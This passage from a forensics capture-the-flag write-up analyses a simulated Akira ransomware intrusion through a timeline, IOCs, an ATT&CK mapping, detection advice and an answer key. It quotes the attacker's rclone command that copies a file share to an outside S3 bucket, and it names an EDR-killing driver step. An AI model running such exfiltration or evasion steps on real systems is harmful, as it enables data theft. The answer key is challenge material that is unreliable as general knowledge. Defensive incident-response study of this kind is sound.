* **Concept:** rclone syntax is `rclone copy <source> <remote>:<bucket>`, with `--s3-no-check-bucket` skipping bucket-existence checks. Attempt 2's failure reason is inferred from the follow-up `ls`/`-h`/`--config` behaviour, not shown directly in the history.
* **Manual method:** read the history **in order**; the *first* occurrence of `mrc copy` is the answer (watch the exact characters).
* **FLARE VM tool:** Notepad++ (Ctrl+F `mrc copy`, *Find All*).
* **Pattern:** *operators make typos — the failed attempts are the richest evidence* (they reveal intent, target and the path of the config file). **IR action:** recover `.\mrc\mrc\rclone.conf` — it holds the attacker's S3 endpoint/credentials for takedown and attribution.

### Q7 — What is the original tool name for `mrc.exe`?
**Answer:** `rclone.exe`

![rclone.conf usage](evidence/COL_q7_rclone_conf_usage.png)
*The third attempt references `.\mrc\mrc\rclone.conf` (highlighted) — rclone's config file.*

![VirusTotal](evidence/COL_q8_virustotal_sha256.png)
*VirusTotal for the hash: **original file name `rclone.exe`**, 81.25 MB, 64-bit PE, **1/69** detections.*

* **Concept:** rclone is a legitimate "rsync for cloud storage" that ransomware crews routinely rename and abuse. Clues: the **`rclone.conf`** file name, the CLI syntax (`copy`, `--s3-…`, `--progress`), and the PE *OriginalFileName* resource.
* **Manual method:** hash the file → VirusTotal *Details → Names*; or read PE version info (*OriginalFilename*).
* **FLARE VM tool:** `Get-FileHash`, **Detect It Easy**/**PE-bear**, **strings** (`rclone`), VirusTotal.
* **Pattern:** *a renamed legit tool keeps its metadata and its command-line grammar.* The **1/69** detection rate shows why AV missed it — it is a clean, dual-use tool, so detect on **behaviour** (large outbound copy to S3 from a server) instead.

### Q8 — What is the SHA256 of `mrc.exe`?
**Answer:** `033eee51c9ad47c2de2624b6674d355274bcd6cf0027a5f85db4437ba24ae81c`

*(Evidence: the VirusTotal page above, searching this hash.)*

* **Concept:** the hash identifies the exact binary. Sysmon records `Hashes=SHA1/MD5/SHA256` at process start (when Sysmon was running), Amcache stores the **SHA1** (pivot it on VirusTotal to get the SHA256), and the file itself can simply be hashed if it's in the triage.
* **Manual method:** hash the file, or read the `Hashes` field of the Sysmon Event 1 for `mrc.exe`.
* **FLARE VM tool:** `Get-FileHash -Algorithm SHA256 .\mrc.exe` or **HashMyFiles**; for Amcache use AmcacheParser then VirusTotal.
* **Pattern:** the VT page title shows the *original* filename, so the hash search also answers Q7.

### Q9 — What was the full UNC path the attacker exfiltrated from?
**Answer:** `\\rebel-SRV01.rebelalliance.local\Share`

![Exfil source](evidence/COL_q9_exfil_source_unc.png)
*The source path of the working command: `…copy "\\rebel-SRV01.rebelalliance.local\Share" aws:bigmac.bkt --progress --s3-no-check-bucket`.*

* **Concept:** rclone **read the share over SMB from another host** and uploaded it to the bucket `bigmac.bkt`. It matches the earlier `cd \\rebel-SRV01.rebelalliance.local\Share` found by ShareFinder.
* **Manual method:** the first positional argument of `mrc copy`; confirm with SMB server logs on SRV01 (`SMBServer`, Security 5140/5145) for the copy window.
* **FLARE VM tool:** Notepad++; EvtxECmd for `5140/5145`.
* **Pattern:** *discovery → listing (`cd`/`ls`) → copy* — the share the attacker browsed is the share they stole. Scope the breach from this path.

---

## 🎉 Survey

**Flag:** `Null{HopeYouHadFun!}`

---

## 11. 🕒 Master timeline (UTC)

> Times converted to UTC (ASA log `-05:00`, Event Viewer grid UTC+05:30). Defense Evasion events are listed separately because they come from the 2026-11-26 `C` collection.

| UTC time | Host | Event | Source |
|---|---|---|---|
| 2026-11-05 02:01:05 *(ASA 11-04 21:01:05 −05:00)* | ASA | Failed VPN logins for `Gilles` from `198.51.100.7` | ASA 113005 |
| 2026-11-05 02:07:07 *(ASA 21:07:07 −05:00)* | ASA | Successful VPN login; `192.168.20.10` assigned | ASA 113004/722051 |
| 2026-11-06 01:03:05 | SRV01 | First RDP records from `198.51.100.7` | RdpCoreTS |
| 2026-11-06 01:16:12 | SRV01 | Defender detects `C:\ProgramData\ISF.ps1` (PowSploit) | Defender 1117 |
| 2026-11-06 01:46:51 | SRV01 | `notepad.exe \\10.5.10.23\AdminTools\creds.txt` as Gilles | Sysmon 1 |
| 2026-11-06 02:12:02 | DC01 | `Microsoft_ADsk.exe` (AnyDesk 9.8.3) runs as `domainadmin` | Sysmon 1 |
| 2026-11-06 02:17:14 | DC01 | Domain account `Jeffrey.Adams` created | Security 4720 |
| 2026-11-06 02:32:43 | SRV01 | `net localgroup administrators Jeffrey /add` | Sysmon 1 |
| 2026-11-06 02:44:42 | SRV02 | `ISF.ps1` script block logged (ShareFinder) | PowerShell 4104 |
| 2026-11-06 02:53:38 | SRV02 * | `mrc.exe` first appears | MFT `$FN` |
| 2026-11-06 02:54:49 | SRV02 * | `mrc.exe` copied to `System32` | MFT `$FN` |
| 2026-11-06 03:15:03 | WS01 | Local account `Jeffrey` created | Sysmon 1 / 4720 |
| 2026-11-06 03:20:18 | WS01 | First AnyDesk session from `71.205.100.56` | `ad.trace` |
| 2026-11-06 03:21:58 | WS01 | RDP session reconnection | LSM 25 |
| 2026-11-06 03:27:49 *(ASA 11-05 22:27:49 −05:00)* | ASA | Another VPN login by `Gilles` from `198.51.100.7` | ASA 113039/722051 |
| 2026-11-06 03:28:47 | WS01 | `win.exe` transfer via AnyDesk finished | `ad.trace` |
| 2026-11-06 03:29:38 | WS01 | `win.exe` (6,239,893 B) file record created | MFT |
| 2026-11-06 03:33:04 | SRV02 | **First `.akira` file** | MFT |
| 2026-11-06 03:39:12 | DC01 | `\\10.5.10.30\c$\ProgramData\win\win.exe` drops `akira_readme.txt` | Sysmon 11 |
| 2026-11-06 04:17–04:28 | all | KAPE triage collections | folder names |
| 2026-11-26 04:28:37 | SRV01 | `PCManager.exe -n msmpeng.exe` + driver service `HNOs2Ec` installed | 4688 / 7045 |
| 2026-11-26 04:29:00 | SRV01 | Elastic Endpoint service crashes (7031) | System 7031 |

\* The active Timeline Explorer tab in the Q4/Q5 screenshot is the **SRV02** MFT export, so the `mrc.exe` rows are attributed to SRV02.

> Worth noting: the exfiltration tooling landed at 02:53:38, about **40 minutes before the first encrypted file** (03:33:04) — the attacker had time to steal first and encrypt afterwards (double extortion).

---

## 12. 🧾 IOCs

| Type | Value |
|---|---|
| Attacker VPN IP | `198.51.100.7` |
| Attacker real IP (AnyDesk) | `71.205.100.56` |
| Attacker AnyDesk ID | `1797910228` |
| VPN pool address used | `192.168.20.10` |
| VPN client string | `AnyConnect-compatible OpenConnect VPN Agent v9.21-5` |
| Attacker workstation name | `kali` |
| Compromised / created accounts | `Gilles`, `domainadmin` (used), `Jeffrey.Adams`, local `Jeffrey` |
| Password | `Coffe4life` |
| AWS bucket | `hxxps://s3.us-east-1.amazonaws.com/bigmac.io/` → `ISF.ps1`, `PCManager.zip`, `mrc.zip` |
| Exfil destination | `aws:bigmac.bkt` |
| Files | `C:\ProgramData\ISF.ps1`, `C:\ProgramData\Microsoft_ADsk.exe`, `C:\ProgramData\win\win.exe`, `C:\Windows\System32\mrc.exe`, `C:\ProgramData\mrc\mrc\rclone.conf`, `C:\Program Files\Honor\PCManager\PCManager.exe`, `…\HNOs2Ec.sys` |
| Driver service | `HNOs2Ec` |
| AnyDesk installer SHA1 | `67C0A8C51FD7007D08BDC40C3B55CC18BAE17D76` |
| `mrc.exe` (rclone) SHA256 | `033eee51c9ad47c2de2624b6674d355274bcd6cf0027a5f85db4437ba24ae81c` |
| Ransomware | `win.exe` (6,239,893 B), `*.akira`, `akira_readme.txt` |

---

## 13. 🎯 MITRE ATT&CK mapping

| Tactic | Technique | Evidence |
|---|---|---|
| Initial Access | T1133 External Remote Services, T1078 Valid Accounts | VPN login as `Gilles` |
| Credential Access | T1110 Brute Force (password guessing), T1552.001 Credentials in Files | 113005 → 113004; `creds.txt` |
| Discovery | T1135 Network Share Discovery, T1083 File & Directory Discovery | `Invoke-ShareFinder`, Notepad on UNC |
| Lateral Movement | T1021.001 Remote Desktop Protocol | SRV01, WS01 RDP |
| Persistence | T1136.001/.002 Create Account, T1219 Remote Access Software, T1036.005 Masquerading | `Jeffrey(.Adams)`, `Microsoft_ADsk.exe` |
| Defense Evasion | T1562.001 Impair Defenses, T1068/BYOVD, T1036 Masquerading | `HNOs2Ec`, `PCManager.exe -n …`, Defender disable attempts |
| Command & Control / Ingress | T1105 Ingress Tool Transfer | S3 downloads, AnyDesk file transfer |
| Exfiltration | T1567.002 Exfiltration to Cloud Storage | rclone → S3 |
| Impact | T1486 Data Encrypted for Impact | `.akira`, `akira_readme.txt` |

---

## 14. 🛡️ Detections & lessons learned

**What would have stopped or exposed this earlier**
1. **MFA on the VPN** + account lockout/throttling → defeats the credential-guessing entry. Alert on `113005 × N → 113004` per user/IP.
2. **Allow-list VPN clients** — alert on `722055` client strings that aren't the corporate agent (OpenConnect/Linux).
3. **Alert on 4720/4732 on DCs and servers** outside change windows, and on `net user … /add` + `net localgroup administrators … /add` command lines.
4. **Block unmanaged RMM tools** (AnyDesk) and alert on masquerading (`OriginalFileName ≠ Image`).
5. **Tamper-resistant EDR:** block loading of known-vulnerable drivers (HVCI / vulnerable driver blocklist / WDAC); alert on **7045 kernel drivers** + **7031/7034 on security services**.
6. **Egress control & S3 allow-listing**; alert on `*.amazonaws.com` access from servers and on rclone behaviour (many SMB reads → large S3 PUTs).
7. **PowerShell logging** (4104 + transcription) and **command-line process auditing (4688)** — they gave us scripts, comments, passwords and kill lists.
8. **Ransomware canaries only help if the EDR survives** — watch for canary-file changes as a *tripwire for the EDR having been killed*.

**Analyst takeaways**
* Open the **XML view** for UTC; convert ASA `-05:00`.
* Don't pivot on a **pool IP alone** — it's recycled (`192.168.20.10`).
* Compare **all hosts** before declaring "first".
* `$FN` over `$SI` for arrival times; **operators' typos** are evidence.
* One S3 bucket tied discovery, EDR-killing and exfiltration together.

---

## 15. ✅ Quick answer sheet

| Section | Q | Answer |
|---|---|---|
| Initial Access | 1 | `198.51.100.7` |
| | 2 | `Gilles` |
| | 3 | `user` |
| | 4 | `192.168.20.10` |
| | 5 | `1h:37m:45s` |
| | 6 | `False` |
| | 7 | `AnyConnect-compatible OpenConnect VPN Agent v9.21-5` |
| Discovery | 1 | `REBEL-SRV01` |
| | 2 | `kali` |
| | 3 | `Trojan:PowerShell/PowSploit!MTB` |
| | 4 | `Invoke-ShareFinder -CheckShareAccess` |
| | 5 | `https://github.com/mattifestation/psreflect` |
| | 6 | `\\10.5.10.23\AdminTools\creds.txt` |
| Persistence | 1 | `Jeffrey.Adams` |
| | 2 | `67C0A8C51FD7007D08BDC40C3B55CC18BAE17D76` |
| | 3 | `Coffe4life` |
| | 4 | `9.8.3` |
| | 5 | `pe32_i386` |
| | 6 | `2026-11-06 02:32:43` |
| | 7 | `2026-11-06 03:15:03` |
| Lateral Movement | 1 | `198.51.100.7` |
| | 2 | `C:\ProgramData\Microsoft_ADsk.exe` |
| | 3 | `2026-11-06 03:20:18` |
| | 4 | `71.205.100.56` |
| | 5 | `2026-11-06 03:21:58` |
| Defense Evasion | 1 | `2026-11-26 04:28:37` |
| | 2 | `C:\Program Files\Honor\PCManager\PCManager.exe` |
| | 3 | `msmpeng.exe` |
| | 4 | `Run the configured recovery program` |
| | 5 | `HNOs2Ec` |
| Impact | 1 | `.akira` |
| | 2 | `2026-11-06 03:33:04` |
| | 3 | `win.exe` |
| | 4 | `\\10.5.10.30\c$\ProgramData\win\win.exe` |
| | 5 | `34s` |
| | 6 | `6239893` |
| | 7 | `2026-11-06 03:28:47` |
| Collection | 1 | `powershell.exe` |
| | 2 | `mrc.exe` |
| | 3 | `https://s3.us-east-1.amazonaws.com/bigmac.io/mrc.zip` |
| | 4 | `2026-11-06 02:53:38` |
| | 5 | `2026-11-06 02:54:49` |
| | 6 | `mrc copy "\\rebel-SRV01.rebelalliance.local\Share" aws:bigmac.bkt --progress --s3-no-check bucket` |
| | 7 | `rclone.exe` |
| | 8 | `033eee51c9ad47c2de2624b6674d355274bcd6cf0027a5f85db4437ba24ae81c` |
| | 9 | `\\rebel-SRV01.rebelalliance.local\Share` |
| Survey | 1 | `Null{HopeYouHadFun!}` |

---

*Writeup by the analyst • Tools: KAPE triage, Event Viewer, EvtxECmd, MFTECmd, Timeline Explorer, Registry Explorer, klogg/Notepad++, VirusTotal • Platform: Windows 10 FLARE VM*

<p align="center">
  <img src="evidence/meme_spongebob_done.gif" width="300" alt="Case closed">
  <br><b>Case closed. 🧽</b>
</p>
